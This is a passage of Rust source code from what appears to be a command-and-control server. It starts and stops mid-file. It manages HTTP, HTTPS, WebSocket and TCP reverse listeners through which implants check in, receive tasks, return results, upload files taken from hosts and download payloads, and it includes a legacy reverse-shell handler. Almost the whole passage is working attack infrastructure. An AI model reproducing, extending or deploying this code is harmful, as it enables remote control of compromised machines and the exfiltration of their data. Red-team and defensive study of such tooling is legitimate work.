    let project_id = payload
        .get("project_id")
        .and_then(Value::as_str)
        .map(str::to_owned)
        .or_else(|| {
            current
                .try_get::<Option<String>, _>("project_id")
                .ok()
                .flatten()
        });
    let profile_id = payload
        .get("profile_id")
        .and_then(Value::as_str)
        .map(str::to_owned)
        .or_else(|| {
            current
                .try_get::<Option<String>, _>("profile_id")
                .ok()
                .flatten()
        });
    let remark = payload
        .get("remark")
        .and_then(Value::as_str)
        .map(str::to_owned)
        .unwrap_or_else(|| current.get::<String, _>("remark"));
    sqlx::query(
        "UPDATE c2_listeners SET name = ?, project_id = ?, bind_host = ?, bind_port = ?, profile_id = ?, remark = ?, config_json = ? WHERE id = ?",
    )
    .bind(name)
    .bind(project_id)
    .bind(bind_host)
    .bind(bind_port)
    .bind(profile_id)
    .bind(remark)
    .bind(config.to_string())
    .bind(&id)
    .execute(state.db.pool())
    .await
    .map_err(DatabaseError::from)?;
    let row = listener_row(&state, &id).await?;
    Ok(Json(json!({ "listener": listener_json(&row) })))
}

async fn delete_listener(
    State(state): State<AppState>,
    authenticated: Authenticated,
    Path(id): Path<String>,
) -> Result<Json<Value>, ApiError> {
    let row = authorize_listener_row(&state, &authenticated, &id).await?;
    if row.get::<String, _>("status") == "running" {
        return Err(ApiError::Conflict("stop listener before deleting".into()));
    }
    sqlx::query("DELETE FROM c2_listeners WHERE id = ?")
        .bind(&id)
        .execute(state.db.pool())
        .await
        .map_err(DatabaseError::from)?;
    Ok(Json(json!({ "deleted": true })))
}

async fn start_listener(
    State(state): State<AppState>,
    authenticated: Authenticated,
    Path(id): Path<String>,
) -> Result<Json<Value>, ApiError> {
    let row = authorize_listener_row(&state, &authenticated, &id).await?;
    let listener_type = row.get::<String, _>("type");
    match listener_type.as_str() {
        "websocket" => return start_websocket_listener(&state, &id, &row).await,
        "tcp_reverse" => return start_tcp_listener(&state, &id, &row).await,
        "https_beacon" => return start_https_listener(&state, &id, &row).await,
        "http" | "http_beacon" => {}
        _ => {
            return Err(ApiError::BadRequest(format!(
                "unsupported listener type: {listener_type}"
            )));
        }
    }
    let config: Value =
        serde_json::from_str(&row.get::<String, _>("config_json")).unwrap_or_else(|_| json!({}));
    let checkin_path = validate_route_path(&configured_path(
        &config,
        "beacon_check_in_path",
        "/check_in",
    ))?;
    let tasks_path = validate_route_path(&configured_path(&config, "beacon_tasks_path", "/tasks"))?;
    let result_path =
        validate_route_path(&configured_path(&config, "beacon_result_path", "/result"))?;
    let upload_path =
        validate_route_path(&configured_path(&config, "beacon_upload_path", "/upload"))?;
    let file_path = validate_route_path(&configured_path(&config, "beacon_file_path", "/file/"))?;
    let file_route = file_route(&file_path);
    let bind_host = row.get::<String, _>("bind_host");
    let bind_port = row.get::<i64, _>("bind_port");
    let bind_address = format!("{bind_host}:{bind_port}");
    let tcp = tokio::net::TcpListener::bind(&bind_address)
        .await
        .map_err(|error| {
            ApiError::Conflict(format!(
                "failed to bind listener at {bind_address}: {error}"
            ))
        })?;
    let generation = Uuid::new_v4().to_string();
    let (stop_tx, mut stop_rx) = watch::channel(false);
    {
        let mut listeners = state
            .c2_runtime
            .listeners
            .lock()
            .map_err(|_| ApiError::Internal("listener registry lock poisoned".into()))?;
        if listeners.contains_key(&id) {
            return Err(ApiError::Conflict("listener is already running".into()));
        }
        listeners.insert(
            id.clone(),
            RunningListener {
                stop: stop_tx,
                generation: generation.clone(),
            },
        );
    }
    let token = listener_implant_token(&state, &row).await?;
    let encryption_key = listener_encryption_key(&state, &id, &row).await?;
    let response_headers = listener_profile_response_headers(&state, &row).await;
    let runtime = BeaconRuntime {
        app: state.clone(),
        listener_id: id.clone(),
        token_hash: listener_token_hash(&token),
        encryption_key,
        response_headers,
    };
    let app = Router::new()
        .route(&checkin_path, post(beacon_checkin))
        .route(&tasks_path, get(beacon_tasks))
        .route(&result_path, post(beacon_result))
        .route(&upload_path, post(beacon_upload))
        .route(&file_route, get(beacon_file))
        .with_state(runtime);
    let serve_state = state.clone();
    let serve_id = id.clone();
    tokio::spawn(async move {
        let result = axum::serve(tcp, app)
            .with_graceful_shutdown(async move {
                while !*stop_rx.borrow() {
                    if stop_rx.changed().await.is_err() {
                        break;
                    }
                }
            })
            .await;
        if let Ok(mut listeners) = serve_state.c2_runtime.listeners.lock()
            && listeners
                .get(&serve_id)
                .is_some_and(|listener| listener.generation == generation)
        {
            listeners.remove(&serve_id);
        }
        if let Err(error) = result {
            let message = format!("listener runtime stopped unexpectedly: {error}");
            let _ = sqlx::query(
                "UPDATE c2_listeners SET status = 'failed', last_error = ? WHERE id = ?",
            )
            .bind(&message)
            .bind(&serve_id)
            .execute(serve_state.db.pool())
            .await;
            emit_event(
                &serve_state,
                "error",
                "listener",
                None,
                None,
                &message,
                json!({"listener_id": serve_id}),
            )
            .await;
        }
    });
    sqlx::query(
        "UPDATE c2_listeners SET status = 'running', started_at = ?, last_error = NULL WHERE id = ?",
    )
    .bind(sqlite_time_now())
    .bind(&id)
    .execute(state.db.pool())
    .await
    .map_err(DatabaseError::from)?;
    emit_event(
        &state,
        "info",
        "listener",
        None,
        None,
        "listener started",
        json!({
            "listener_id": id,
            "address": bind_address,
            "check_in_path": checkin_path,
            "tasks_path": tasks_path,
            "result_path": result_path,
            "upload_path": upload_path,
            "file_path": file_path,
        }),
    )
    .await;
    let row = listener_row(&state, &id).await?;
    Ok(Json(json!({ "listener": listener_json(&row) })))
}

async fn stop_listener(
    State(state): State<AppState>,
    authenticated: Authenticated,
    Path(id): Path<String>,
) -> Result<Json<Value>, ApiError> {
    authorize_listener_row(&state, &authenticated, &id).await?;
    if let Ok(mut listeners) = state.c2_runtime.listeners.lock()
        && let Some(running) = listeners.remove(&id)
    {
        let _ = running.stop.send(true);
    }
    if let Ok(mut connections) = state.c2_runtime.websocket_connections.lock() {
        let prefix = format!("{id}\u{0}");
        connections.retain(|key, _| !key.starts_with(&prefix));
    }
    sqlx::query("UPDATE c2_listeners SET status = 'stopped' WHERE id = ?")
        .bind(&id)
        .execute(state.db.pool())
        .await
        .map_err(DatabaseError::from)?;
    emit_event(
        &state,
        "info",
        "listener",
        None,
        None,
        "listener stopped",
        json!({"listener_id": id}),
    )
    .await;
    Ok(Json(json!({ "stopped": true })))
}

async fn wait_for_listener_stop(stop_rx: &mut watch::Receiver<bool>) {
    while !*stop_rx.borrow() {
        if stop_rx.changed().await.is_err() {
            break;
        }
    }
}

async fn start_https_listener(
    state: &AppState,
    id: &str,
    row: &sqlx::sqlite::SqliteRow,
) -> Result<Json<Value>, ApiError> {
    ensure_rustls_provider();
    let config: Value =
        serde_json::from_str(&row.get::<String, _>("config_json")).unwrap_or_else(|_| json!({}));
    let checkin_path = validate_route_path(&configured_path(
        &config,
        "beacon_check_in_path",
        "/check_in",
    ))?;
    let tasks_path = validate_route_path(&configured_path(&config, "beacon_tasks_path", "/tasks"))?;
    let result_path =
        validate_route_path(&configured_path(&config, "beacon_result_path", "/result"))?;
    let upload_path =
        validate_route_path(&configured_path(&config, "beacon_upload_path", "/upload"))?;
    let file_path = validate_route_path(&configured_path(&config, "beacon_file_path", "/file/"))?;
    let file_route = file_route(&file_path);
    let bind_address = format!(
        "{}:{}",
        row.get::<String, _>("bind_host"),
        row.get::<i64, _>("bind_port")
    );
    let tcp = std::net::TcpListener::bind(&bind_address).map_err(|error| {
        ApiError::Conflict(format!(
            "failed to bind listener at {bind_address}: {error}"
        ))
    })?;
    tcp.set_nonblocking(true)
        .map_err(|error| ApiError::Internal(error.to_string()))?;
    let configured_cert = configured_path(&config, "tls_cert_path", "");
    let configured_key = configured_path(&config, "tls_key_path", "");
    let (certificate, private_key) = if !configured_cert.is_empty() && !configured_key.is_empty() {
        (
            tokio::fs::read(&configured_cert).await.map_err(|error| {
                ApiError::BadRequest(format!("failed to read TLS certificate: {error}"))
            })?,
            tokio::fs::read(&configured_key).await.map_err(|error| {
                ApiError::BadRequest(format!("failed to read TLS key: {error}"))
            })?,
        )
    } else {
        let generated =
            rcgen::generate_simple_self_signed(vec!["localhost".into(), "127.0.0.1".into()])
                .map_err(|error| {
                    ApiError::Internal(format!("failed to generate TLS certificate: {error}"))
                })?;
        (
            generated.cert.pem().into_bytes(),
            generated.key_pair.serialize_pem().into_bytes(),
        )
    };
    let tls = axum_server::tls_rustls::RustlsConfig::from_pem(certificate, private_key)
        .await
        .map_err(|error| {
            ApiError::BadRequest(format!("invalid TLS certificate or key: {error}"))
        })?;
    let token = listener_implant_token(state, row).await?;
    let encryption_key = listener_encryption_key(state, id, row).await?;
    let response_headers = listener_profile_response_headers(state, row).await;
    let runtime = BeaconRuntime {
        app: state.clone(),
        listener_id: id.to_owned(),
        token_hash: listener_token_hash(&token),
        encryption_key,
        response_headers,
    };
    let app = Router::new()
        .route(&checkin_path, post(beacon_checkin))
        .route(&tasks_path, get(beacon_tasks))
        .route(&result_path, post(beacon_result))
        .route(&upload_path, post(beacon_upload))
        .route(&file_route, get(beacon_file))
        .with_state(runtime);
    let generation = Uuid::new_v4().to_string();
    let (stop_tx, mut stop_rx) = watch::channel(false);
    {
        let mut listeners = state
            .c2_runtime
            .listeners
            .lock()
            .map_err(|_| ApiError::Internal("listener registry lock poisoned".into()))?;
        if listeners.contains_key(id) {
            return Err(ApiError::Conflict("listener is already running".into()));
        }
        listeners.insert(
            id.to_owned(),
            RunningListener {
                stop: stop_tx,
                generation: generation.clone(),
            },
        );
    }
    let handle = axum_server::Handle::new();
    let shutdown_handle = handle.clone();
    tokio::spawn(async move {
        wait_for_listener_stop(&mut stop_rx).await;
        shutdown_handle.graceful_shutdown(Some(Duration::from_secs(2)));
    });
    let serve_state = state.clone();
    let serve_id = id.to_owned();
    tokio::spawn(async move {
        let result = axum_server::from_tcp_rustls(tcp, tls)
            .handle(handle)
            .serve(app.into_make_service())
            .await;
        if let Ok(mut listeners) = serve_state.c2_runtime.listeners.lock()
            && listeners
                .get(&serve_id)
                .is_some_and(|listener| listener.generation == generation)
        {
            listeners.remove(&serve_id);
        }
        if let Err(error) = result {
            let message = format!("listener runtime stopped unexpectedly: {error}");
            let _ = sqlx::query(
                "UPDATE c2_listeners SET status = 'failed', last_error = ? WHERE id = ?",
            )
            .bind(&message)
            .bind(&serve_id)
            .execute(serve_state.db.pool())
            .await;
            emit_event(
                &serve_state,
                "error",
                "listener",
                None,
                None,
                &message,
                json!({"listener_id": serve_id}),
            )
            .await;
        }
    });
    sqlx::query(
        "UPDATE c2_listeners SET status = 'running', started_at = ?, last_error = NULL WHERE id = ?",
    )
    .bind(sqlite_time_now())
    .bind(id)
    .execute(state.db.pool())
    .await
    .map_err(DatabaseError::from)?;
    emit_event(
        state,
        "info",
        "listener",
        None,
        None,
        "HTTPS beacon listener started",
        json!({
            "listener_id": id,
            "address": bind_address,
            "check_in_path": checkin_path,
            "tasks_path": tasks_path,
            "result_path": result_path,
            "tls": "rustls",
        }),
    )
    .await;
    let row = listener_row(state, id).await?;
    Ok(Json(json!({ "listener": listener_json(&row) })))
}

#[allow(deprecated)]
fn ensure_rustls_provider() {
    let _ = rustls::crypto::ring::default_provider().install_default();
}

async fn start_websocket_listener(
    state: &AppState,
    id: &str,
    row: &sqlx::sqlite::SqliteRow,
) -> Result<Json<Value>, ApiError> {
    let config: Value =
        serde_json::from_str(&row.get::<String, _>("config_json")).unwrap_or_else(|_| json!({}));
    let default_path =
        if configured_path(&config, "beacon_check_in_path", "/check_in") == "/check_in" {
            "/ws"
        } else {
            &configured_path(&config, "beacon_check_in_path", "/check_in")
        };
    let ws_path = validate_route_path(&configured_path(&config, "beacon_ws_path", default_path))?;
    let bind_address = format!(
        "{}:{}",
        row.get::<String, _>("bind_host"),
        row.get::<i64, _>("bind_port")
    );
    let tcp = TcpListener::bind(&bind_address).await.map_err(|error| {
        ApiError::Conflict(format!(
            "failed to bind listener at {bind_address}: {error}"
        ))
    })?;
    let token = listener_implant_token(state, row).await?;
    let encryption_key = listener_encryption_key(state, id, row).await?;
    let runtime = BeaconRuntime {
        app: state.clone(),
        listener_id: id.to_owned(),
        token_hash: listener_token_hash(&token),
        encryption_key,
        response_headers: Vec::new(),
    };
    let generation = Uuid::new_v4().to_string();
    let (stop_tx, mut stop_rx) = watch::channel(false);
    {
        let mut listeners = state
            .c2_runtime
            .listeners
            .lock()
            .map_err(|_| ApiError::Internal("listener registry lock poisoned".into()))?;
        if listeners.contains_key(id) {
            return Err(ApiError::Conflict("listener is already running".into()));
        }
        listeners.insert(
            id.to_owned(),
            RunningListener {
                stop: stop_tx,
                generation: generation.clone(),
            },
        );
    }
    let app = Router::new()
        .route(&ws_path, get(websocket_upgrade))
        .with_state(runtime);
    let serve_state = state.clone();
    let serve_id = id.to_owned();
    tokio::spawn(async move {
        let result = axum::serve(tcp, app)
            .with_graceful_shutdown(async move {
                wait_for_listener_stop(&mut stop_rx).await;
            })
            .await;
        if let Ok(mut listeners) = serve_state.c2_runtime.listeners.lock()
            && listeners
                .get(&serve_id)
                .is_some_and(|listener| listener.generation == generation)
        {
            listeners.remove(&serve_id);
        }
        if let Err(error) = result {
            let message = format!("listener runtime stopped unexpectedly: {error}");
            let _ = sqlx::query(
                "UPDATE c2_listeners SET status = 'failed', last_error = ? WHERE id = ?",
            )
            .bind(&message)
            .bind(&serve_id)
            .execute(serve_state.db.pool())
            .await;
            emit_event(
                &serve_state,
                "error",
                "listener",
                None,
                None,
                &message,
                json!({"listener_id": serve_id}),
            )
            .await;
        }
    });
    sqlx::query(
        "UPDATE c2_listeners SET status = 'running', started_at = ?, last_error = NULL WHERE id = ?",
    )
    .bind(sqlite_time_now())
    .bind(id)
    .execute(state.db.pool())
    .await
    .map_err(DatabaseError::from)?;
    emit_event(
        state,
        "info",
        "listener",
        None,
        None,
        "WebSocket beacon listener started",
        json!({"listener_id": id, "address": bind_address, "path": ws_path}),
    )
    .await;
    let row = listener_row(state, id).await?;
    Ok(Json(json!({ "listener": listener_json(&row) })))
}

async fn start_tcp_listener(
    state: &AppState,
    id: &str,
    row: &sqlx::sqlite::SqliteRow,
) -> Result<Json<Value>, ApiError> {
    let config: Value =
        serde_json::from_str(&row.get::<String, _>("config_json")).unwrap_or_else(|_| json!({}));
    let allow_legacy_shell = config
        .get("allow_legacy_shell")
        .and_then(Value::as_bool)
        .unwrap_or(false);
    let bind_address = format!(
        "{}:{}",
        row.get::<String, _>("bind_host"),
        row.get::<i64, _>("bind_port")
    );
    let tcp = TcpListener::bind(&bind_address).await.map_err(|error| {
        ApiError::Conflict(format!(
            "failed to bind listener at {bind_address}: {error}"
        ))
    })?;
    let token = listener_implant_token(state, row).await?;
    let encryption_key = listener_encryption_key(state, id, row).await?;
    let runtime = BeaconRuntime {
        app: state.clone(),
        listener_id: id.to_owned(),
        token_hash: listener_token_hash(&token),
        encryption_key,
        response_headers: Vec::new(),
    };
    let generation = Uuid::new_v4().to_string();
    let (stop_tx, mut stop_rx) = watch::channel(false);
    {
        let mut listeners = state
            .c2_runtime
            .listeners
            .lock()
            .map_err(|_| ApiError::Internal("listener registry lock poisoned".into()))?;
        if listeners.contains_key(id) {
            return Err(ApiError::Conflict("listener is already running".into()));
        }
        listeners.insert(
            id.to_owned(),
            RunningListener {
                stop: stop_tx,
                generation: generation.clone(),
            },
        );
    }
    let serve_id = id.to_owned();
    tokio::spawn(async move {
        loop {
            tokio::select! {
                accepted = tcp.accept() => {
                    match accepted {
                        Ok((stream, peer)) => {
                            let runtime = runtime.clone();
                            let mut connection_stop = stop_rx.clone();
                            tokio::spawn(async move {
                                let _ = handle_tcp_connection(runtime, stream, peer, allow_legacy_shell, &mut connection_stop).await;
                            });
                        }
                        Err(error) => {
                            if *stop_rx.borrow() {
                                break;
                            }
                            emit_event(
                                &runtime.app,
                                "warning",
                                "listener",
                                None,
                                None,
                                &format!("TCP listener accept failed: {error}"),
                                json!({"listener_id": serve_id}),
                            ).await;
                        }
                    }
                }
                _ = wait_for_listener_stop(&mut stop_rx) => break,
            }
        }
        if let Ok(mut listeners) = runtime.app.c2_runtime.listeners.lock()
            && listeners
                .get(&serve_id)
                .is_some_and(|listener| listener.generation == generation)
        {
            listeners.remove(&serve_id);
        }
    });
    sqlx::query(
        "UPDATE c2_listeners SET status = 'running', started_at = ?, last_error = NULL WHERE id = ?",
    )
    .bind(sqlite_time_now())
    .bind(id)
    .execute(state.db.pool())
    .await
    .map_err(DatabaseError::from)?;
    emit_event(
        state,
        "info",
        "listener",
        None,
        None,
        "TCP reverse listener started",
        json!({"listener_id": id, "address": bind_address, "transport": "tcp_beacon"}),
    )
    .await;
    let row = listener_row(state, id).await?;
    Ok(Json(json!({ "listener": listener_json(&row) })))
}

fn task_envelope(task: &Value) -> Value {
    json!({
        "id": task.get("id").cloned().unwrap_or(Value::Null),
        "task_id": task.get("id").cloned().unwrap_or(Value::Null),
        "task_type": task.get("task_type").cloned().unwrap_or(Value::Null),
        "payload": task.get("payload").cloned().unwrap_or_else(|| json!({})),
    })
}

async fn take_task_envelopes(
    app: &AppState,
    session_id: &str,
    limit: usize,
) -> Result<Vec<Value>, ApiError> {
    let listener_type = sqlx::query_scalar::<_, String>(
        "SELECT l.type FROM c2_sessions s JOIN c2_listeners l ON l.id = s.listener_id WHERE s.id = ?",
    )
    .bind(session_id)
    .fetch_optional(app.db.pool())
    .await
    .map_err(DatabaseError::from)?;
    let mut effective_limit = limit;
    if listener_type.as_deref() == Some("tcp_reverse") {
        let active = sqlx::query_scalar::<_, i64>(
            "SELECT COUNT(*) FROM c2_tasks WHERE session_id = ? AND status IN ('sent','running')",
        )
        .bind(session_id)
        .fetch_one(app.db.pool())
        .await
        .map_err(DatabaseError::from)?;
        if active > 0 {
            return Ok(Vec::new());
        }
        effective_limit = 1;
    }
    let mut tasks = Vec::new();
    for _ in 0..effective_limit {
        let Some(task) = take_next_task(app, session_id).await? else {
            break;
        };
        tasks.push(task_envelope(&task));
    }
    Ok(tasks)
}

pub async fn pop_tasks_for_beacon(
    state: &AppState,
    session_id: &str,
    limit: usize,
) -> Result<Vec<Value>, ApiError> {
    take_task_envelopes(state, session_id, limit).await
}

async fn websocket_upgrade(
    websocket: WebSocketUpgrade,
    State(runtime): State<BeaconRuntime>,
    headers: HeaderMap,
) -> Result<Response, ApiError> {
    if !beacon_authorized(&headers, &runtime.token_hash) {
        return Err(ApiError::Unauthorized("invalid implant credentials".into()));
    }
    Ok(websocket.on_upgrade(move |socket| websocket_session(socket, runtime)))
}

async fn websocket_receive(
    socket: &mut WebSocket,
    key: &str,
) -> Result<Option<(String, Value)>, ApiError> {
    let message = match socket.recv().await {
        Some(message) => message,
        None => return Ok(None),
    };
    let encoded = match message {
        Ok(Message::Text(value)) => value.to_string(),
        Ok(Message::Binary(value)) => String::from_utf8(value.to_vec())
            .map_err(|_| ApiError::BadRequest("invalid WebSocket frame encoding".into()))?,
        Ok(Message::Close(_)) => return Ok(None),
        Ok(Message::Ping(_) | Message::Pong(_)) => return Ok(None),
        Err(_) => return Ok(None),
    };
    let plaintext = decrypt_payload(key, &encoded)?;
    let envelope: Value = serde_json::from_slice(&plaintext)
        .map_err(|_| ApiError::BadRequest("invalid WebSocket envelope".into()))?;
    let frame_type = text(&envelope, "type");
    let data = envelope.get("data").cloned().unwrap_or_else(|| json!({}));
    Ok(Some((frame_type, data)))
}

async fn websocket_send(
    socket: &mut WebSocket,
    key: &str,
    frame_type: &str,
    data: Value,
) -> Result<(), ApiError> {
    let plaintext = json!({"type": frame_type, "data": data}).to_string();
    let encoded = encrypt_payload(key, plaintext.as_bytes())?;
    socket
        .send(Message::Text(encoded.into()))
        .await
        .map_err(|error| ApiError::Internal(format!("failed to send WebSocket frame: {error}")))
}

async fn websocket_session(mut socket: WebSocket, runtime: BeaconRuntime) {
    let first = tokio::time::timeout(
        Duration::from_secs(30),
        websocket_receive(&mut socket, &runtime.encryption_key),
    )
    .await;
    let session_id = match first {
        Ok(Ok(Some((frame_type, data)))) if frame_type == "checkin" => {
            match ingest_beacon_checkin(runtime.clone(), &HeaderMap::new(), data, false).await {
                Ok(response) => response
                    .get("session_id")
                    .and_then(Value::as_str)
                    .unwrap_or_default()
                    .to_owned(),
                Err(_) => return,
            }
        }
        _ => return,
    };
    if session_id.is_empty() {
        return;
    }
    let connection_key = websocket_connection_key(&runtime.listener_id, &session_id);
    let connection_id = Uuid::new_v4().to_string();
    if let Ok(mut connections) = runtime.app.c2_runtime.websocket_connections.lock() {
        connections.insert(connection_key.clone(), connection_id.clone());
    }
    let mut poll = tokio::time::interval(Duration::from_millis(500));
    loop {
        if !websocket_connection_owns(&runtime.app, &connection_key, &connection_id) {
            break;
        }
        tokio::select! {
            message = websocket_receive(&mut socket, &runtime.encryption_key) => {
                match message {
                    Ok(Some((frame_type, data))) => {
                        if frame_type == "result" {
                            let _ = apply_beacon_result(&runtime, &data).await;
                        } else if frame_type == "checkin" {
                            let _ = ingest_beacon_checkin(runtime.clone(), &HeaderMap::new(), data, false).await;
                        }
                    }
                    Ok(None) => break,
                    Err(_) => break,
                }
            }
            _ = poll.tick() => {
                if !websocket_connection_owns(&runtime.app, &connection_key, &connection_id) {
                    break;
                }
                if let Ok(tasks) = take_task_envelopes(&runtime.app, &session_id, 10).await {
                    for task in tasks {
                        if websocket_send(&mut socket, &runtime.encryption_key, "task", task).await.is_err() {
                            break;
                        }
                    }
                }
            }
        }
    }
    detach_websocket_connection(&runtime, &connection_key, &connection_id, &session_id).await;
}

fn websocket_connection_owns(state: &AppState, key: &str, connection_id: &str) -> bool {
    state
        .c2_runtime
        .websocket_connections
        .lock()
        .ok()
        .and_then(|connections| connections.get(key).cloned())
        .is_some_and(|current| current == connection_id)
}

async fn detach_websocket_connection(
    runtime: &BeaconRuntime,
    key: &str,
    connection_id: &str,
    session_id: &str,
) {
    let owned = runtime
        .app
        .c2_runtime
        .websocket_connections
        .lock()
        .ok()
        .is_some_and(|mut connections| {
            if connections
                .get(key)
                .is_some_and(|current| current == connection_id)
            {
                connections.remove(key);
                true
            } else {
                false
            }
        });
    if owned {
        let _ = sqlx::query(
            "UPDATE c2_sessions SET status = 'dead' WHERE id = ? AND status IN ('active','sleeping')",
        )
        .bind(session_id)
        .execute(runtime.app.db.pool())
        .await;
    }
}

async fn read_tcp_frame(stream: &mut tokio::net::TcpStream) -> Result<Option<String>, ApiError> {
    let mut header = [0u8; 4];
    match stream.read_exact(&mut header).await {
        Ok(_) => {}
        Err(error) if error.kind() == std::io::ErrorKind::UnexpectedEof => return Ok(None),
        Err(error) => return Err(ApiError::BadRequest(error.to_string())),
    }
    let length = u32::from_be_bytes(header) as usize;
    if length == 0 || length > 64 * 1024 * 1024 {
        return Err(ApiError::BadRequest("invalid TCP beacon frame size".into()));
    }
    let mut payload = vec![0u8; length];
    stream
        .read_exact(&mut payload)
        .await
        .map_err(|error| ApiError::BadRequest(error.to_string()))?;
    String::from_utf8(payload)
        .map(Some)
        .map_err(|_| ApiError::BadRequest("invalid TCP beacon frame encoding".into()))
}

async fn write_tcp_frame(
    stream: &mut tokio::net::TcpStream,
    encoded: &str,
) -> Result<(), ApiError> {
    let bytes = encoded.as_bytes();
    let length = u32::try_from(bytes.len())
        .map_err(|_| ApiError::BadRequest("TCP beacon frame is too large".into()))?;
    stream
        .write_all(&length.to_be_bytes())
        .await
        .map_err(|error| ApiError::BadRequest(error.to_string()))?;
    stream
        .write_all(bytes)
        .await
        .map_err(|error| ApiError::BadRequest(error.to_string()))?;
    Ok(())
}

async fn tcp_session_belongs(runtime: &BeaconRuntime, session_id: &str) -> Result<bool, ApiError> {
    let count = sqlx::query_scalar::<_, i64>(
        "SELECT COUNT(*) FROM c2_sessions WHERE id = ? AND listener_id = ?",
    )
    .bind(session_id)
    .bind(&runtime.listener_id)
    .fetch_one(runtime.app.db.pool())
    .await
    .map_err(DatabaseError::from)?;
    Ok(count > 0)
}

async fn handle_tcp_connection(
    runtime: BeaconRuntime,
    mut stream: tokio::net::TcpStream,
    peer: SocketAddr,
    allow_legacy_shell: bool,
    stop_rx: &mut watch::Receiver<bool>,
) -> Result<(), ApiError> {
    let mut prefix = [0u8; 4];
    let peek = tokio::time::timeout(Duration::from_secs(2), stream.read_exact(&mut prefix)).await;
    if matches!(peek, Ok(Ok(_))) && &prefix == b"CSB1" {
        return handle_tcp_beacon(runtime, stream, peer, stop_rx).await;
    }
    if allow_legacy_shell {
        return handle_legacy_tcp_shell(runtime, stream, peer, stop_rx).await;
    }
    Ok(())
}

async fn handle_tcp_beacon(
    runtime: BeaconRuntime,
    mut stream: tokio::net::TcpStream,
    peer: SocketAddr,
    stop_rx: &mut watch::Receiver<bool>,
) -> Result<(), ApiError> {
    let mut bound_session = String::new();
    loop {
        let frame = tokio::select! {
            frame = read_tcp_frame(&mut stream) => frame?,
            _ = wait_for_listener_stop(stop_rx) => break,
        };
        let Some(encoded) = frame else {
            break;
        };
        let plaintext = decrypt_payload(&runtime.encryption_key, &encoded)?;
        let envelope: Value = serde_json::from_slice(&plaintext)
            .map_err(|_| ApiError::BadRequest("invalid TCP beacon envelope".into()))?;
        let supplied_token = text(&envelope, "token");
        if supplied_token.is_empty() || listener_token_hash(&supplied_token) != runtime.token_hash {
            break;
        }
        let operation = text(&envelope, "op");
        let response = match operation.as_str() {
            "check_in" => {
                let mut check = envelope.get("check").cloned().unwrap_or_else(|| json!({}));
                if check.get("implant_uuid").is_none() {
                    check["implant_uuid"] = check
                        .get("uuid")
                        .cloned()
                        .unwrap_or_else(|| Value::String(format!("tcp_{}", peer.ip())));
                }
                if text(&check, "internal_ip").is_empty() {
                    check["internal_ip"] = Value::String(peer.ip().to_string());
                }
                if !check.get("metadata").is_some_and(Value::is_object) {
                    check["metadata"] = json!({});
                }
                if let Some(metadata) = check.get_mut("metadata").and_then(Value::as_object_mut) {
                    metadata.insert("transport".into(), Value::String("tcp_beacon".into()));
                    metadata.insert("remote".into(), Value::String(peer.to_string()));
                }
                let response =
                    ingest_beacon_checkin(runtime.clone(), &HeaderMap::new(), check.clone(), false)
                        .await?;
                let session_id = response
                    .get("session_id")
                    .and_then(Value::as_str)
                    .unwrap_or_default()
                    .to_owned();
                if !bound_session.is_empty() && bound_session != session_id {
                    break;
                }
                bound_session = session_id.clone();
                json!({
                    "session_id": session_id,
                    "next_sleep": check.get("sleep_seconds").and_then(Value::as_i64).unwrap_or(5),
                    "next_jitter": check.get("jitter_percent").and_then(Value::as_i64).unwrap_or(0),
                    "has_tasks": response.get("has_tasks").and_then(Value::as_bool).unwrap_or(false),
                    "server_time": chrono::Utc::now().timestamp_millis(),
                })
            }
            "tasks" => {
                let session_id = text(&envelope, "session_id");
                if session_id.is_empty()
                    || (!bound_session.is_empty() && session_id != bound_session)
                    || !tcp_session_belongs(&runtime, &session_id).await?
                {
                    break;
                }
                let tasks = take_task_envelopes(&runtime.app, &session_id, 50).await?;
                json!({"tasks": tasks})
            }
            "result" => {
                let report = envelope.get("result").cloned().unwrap_or_else(|| json!({}));
                apply_beacon_result(&runtime, &report).await?
            }
            "upload" => {
                let upload = envelope.get("upload").cloned().unwrap_or_else(|| json!({}));
                let task_id = text(&upload, "task_id");
                if task_id.is_empty()
                    || task_id.chars().any(|character| {
                        !(character.is_ascii_alphanumeric() || matches!(character, '-' | '_'))
                    })
                {
                    break;
                }
                let data = base64::engine::general_purpose::STANDARD
                    .decode(text(&upload, "data_b64"))
                    .map_err(|_| ApiError::BadRequest("invalid upload payload".into()))?;
                let directory = payload_dir(&runtime.app).join("uploads");
                tokio::fs::create_dir_all(&directory)
                    .await
                    .map_err(|error| ApiError::Internal(error.to_string()))?;
                let path = directory.join(format!("{task_id}.bin"));
                let size = data.len();
                crate::atomic_fs::write_atomic_async(path, data, false)
                    .await
                    .map_err(|error| ApiError::Internal(error.to_string()))?;
                json!({"ok": 1, "size": size})
            }
            "file" => {
                let request = envelope.get("file").cloned().unwrap_or_else(|| json!({}));
                let file_id = text(&request, "file_id");
                if file_id.is_empty()
                    || file_id.contains('/')
                    || file_id.contains('\\')
                    || file_id.contains("..")
                {
                    break;
                }
                let path = payload_dir(&runtime.app)
                    .join("downstream")
                    .join(format!("{file_id}.bin"));
                let data = tokio::fs::read(path)
                    .await
                    .map_err(|error| ApiError::NotFound(format!("file not found: {error}")))?;
                json!({
                    "file_data": base64::engine::general_purpose::STANDARD.encode(data),
                })
            }
            _ => break,
        };
        let response = encrypt_payload(&runtime.encryption_key, response.to_string().as_bytes())?;
        write_tcp_frame(&mut stream, &response).await?;
    }
    if !bound_session.is_empty() {
        let _ = sqlx::query("UPDATE c2_sessions SET status = 'dead' WHERE id = ?")
            .bind(&bound_session)
            .execute(runtime.app.db.pool())
            .await;
    }
    Ok(())
}

async fn handle_legacy_tcp_shell(
    runtime: BeaconRuntime,
    mut stream: tokio::net::TcpStream,
    peer: SocketAddr,
    stop_rx: &mut watch::Receiver<bool>,
) -> Result<(), ApiError> {
    let seed = format!("{}|{}", runtime.listener_id, peer.ip());
    let digest = hex::encode(Sha256::digest(seed.as_bytes()));
    let checkin = json!({
        "implant_uuid": format!("legacy_{}", &digest[..24]),
        "hostname": format!("tcp_{}", peer.ip()),
        "username": "unknown",
        "os": "unknown",
        "arch": "unknown",
        "internal_ip": peer.ip().to_string(),
        "sleep_seconds": 1,
        "metadata": {"transport": "tcp_reverse", "remote": peer.to_string()},
    });
    let response =
        ingest_beacon_checkin(runtime.clone(), &HeaderMap::new(), checkin, false).await?;
    let session_id = response
        .get("session_id")
        .and_then(Value::as_str)
        .unwrap_or_default()
        .to_owned();
    let mut poll = tokio::time::interval(Duration::from_millis(250));
    loop {
        tokio::select! {
            _ = wait_for_listener_stop(stop_rx) => break,
            _ = poll.tick() => {
                let Some(task) = take_next_task(&runtime.app, &session_id).await? else {
                    continue;
